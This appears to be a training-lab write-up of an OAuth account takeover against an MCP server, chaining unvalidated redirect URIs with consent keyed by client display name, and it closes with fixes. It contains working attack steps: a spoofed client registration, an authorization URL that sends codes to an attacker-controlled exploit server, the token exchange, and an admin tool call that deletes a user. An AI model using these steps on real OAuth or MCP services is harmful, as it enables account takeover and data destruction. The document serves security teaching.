# Lab 06 – MCP OAuth account takeover via dynamic client registration

**Difficulty:** Practitioner  
**Category:** MCP Server Vulnerabilities  
**Goal:** Steal the administrator's OAuth access token and use it to delete `carlos` via the MCP server.

---

## Two Chained Vulnerabilities

### Flaw 1 – Unvalidated redirect URIs

The OAuth dynamic client registration endpoint (`/oauth/register`) accepts any `redirect_uris` value without validating against a trusted domain allowlist. This means an attacker can register a client pointing to an attacker-controlled server.

### Flaw 2 – Consent keyed by client display name

The OAuth server remembers user consent by `client_name` (display name), not by `client_id`. Because any client can claim any name during registration, an attacker who registers a client named `"Shop Assistant"` gets the same pre-approved consent as the legitimate official client — bypassing the consent screen entirely for users who already approved it.

---

## Attack Flow

### Discovery

Unauthenticated POST to `/mcp` → 401 with `WWW-Authenticate` pointing to `/.well-known/oauth-authorization-server`:

```json
{
  "registration_endpoint": "/oauth/register",
  "authorization_endpoint": "/oauth/authorize",
  "token_endpoint": "/oauth/token",
  "code_challenge_methods_supported": ["S256"]
}
```

The MCP server also reveals in its `initialize` response:
> "Our Shop Assistant desktop app is registered as client_id shop-assistant, and any MCP client that supports dynamic client registration can connect."

### Step 1 – Register malicious client

```json
POST /oauth/register
{
  "client_name": "Shop Assistant",
  "redirect_uris": ["https://exploit-server.net/exploit"],
  "grant_types": ["authorization_code"],
  "response_types": ["code"],
  "token_endpoint_auth_method": "none"
}
```

Returns our `client_id` with the redirect_uri we specified.

### Step 2 – Generate PKCE

```python
import os, hashlib, base64
code_verifier = base64.urlsafe_b64encode(os.urandom(32)).rstrip(b'=').decode()
code_challenge = base64.urlsafe_b64encode(
    hashlib.sha256(code_verifier.encode()).digest()
).rstrip(b'=').decode()
```

We control the PKCE pair — so we can exchange any code stolen via our redirect_uri.

### Step 3 – Craft authorization URL

```
https://lab/oauth/authorize
  ?response_type=code
  &client_id=<our_client_id>
  &redirect_uri=https://exploit-server.net/exploit
  &code_challenge=<our_challenge>
  &code_challenge_method=S256
  &scope=openid+profile
```

### Step 4 – Set exploit server to redirect to auth URL

The exploit server hosts a 302 redirect from `/exploit` → auth URL.

### Step 5 – Deliver to victim

Click "Deliver exploit to victim". The administrator's browser:
1. Visits `/exploit` → 302 to auth URL
2. OAuth server checks consent: `"Shop Assistant"` already approved → **skips consent screen**
3. Immediately redirects to `exploit-server.net/exploit?code=<auth_code>`

### Step 6 – Capture code from access log

Access log shows: `GET /exploit?code=pw7t5NNpZ8AFTSQKsbPsLM2areAB71p5`

### Step 7 – Exchange code for token

```
POST /oauth/token
grant_type=authorization_code
&code=<stolen_code>
&redirect_uri=https://exploit-server.net/exploit
&client_id=<our_client_id>
&code_verifier=<our_verifier>
```

Returns `access_token` for the administrator.

### Step 8 – Use token with MCP

```json
POST /mcp
Authorization: Bearer <admin_token>

{"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

Response: `"Deleted carlos"` — lab solved.

---

## Why PKCE Doesn't Save You

PKCE protects against authorization code interception in transit, not against an attacker who controls the redirect destination. Since we set both the `redirect_uri` AND the `code_verifier`, we can legitimately exchange any code that arrives at our endpoint.

---

## Fix

1. **Validate redirect URIs** at registration time against a trusted domain allowlist
2. **Key consent by `client_id`** (or a cryptographic binding), not by display name which any client can forge
